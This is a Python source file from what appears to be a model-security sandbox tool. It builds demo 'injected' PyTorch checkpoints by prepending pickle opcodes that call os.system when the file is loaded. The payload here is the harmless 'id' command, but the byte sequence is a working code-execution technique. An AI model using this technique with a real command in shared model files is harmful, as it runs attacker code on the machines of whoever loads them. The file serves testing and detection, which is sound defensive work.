"""Build a demo "injected" checkpoint: a real benign PyTorch file plus a harmless payload.

This is how the research datasets create injected malicious samples: a few pickle
opcodes are put in front of the checkpoint's data.pkl, so loading the file runs
``os.system(<command>)`` and then loads the original weights as normal.

The payload here is fixed and harmless: ``id`` (prints the current user). It runs
only when the file is *loaded*, which ModelCage does only inside its sandbox.
This tool never loads anything: it rewrites bytes.

    python -m modelcage.demo inject <benign pytorch_model.bin> <output.bin>
"""
import argparse
import struct
from pathlib import Path
import zipfile

COMMAND = 'id'


def payload(command=COMMAND):
    """PROTO 2, GLOBAL os.system, BINUNICODE command, TUPLE1, REDUCE, POP."""
    text = command.encode()
    return b'\x80\x02cos\nsystem\nX' + struct.pack('<I', len(text)) + text + b'\x85R0'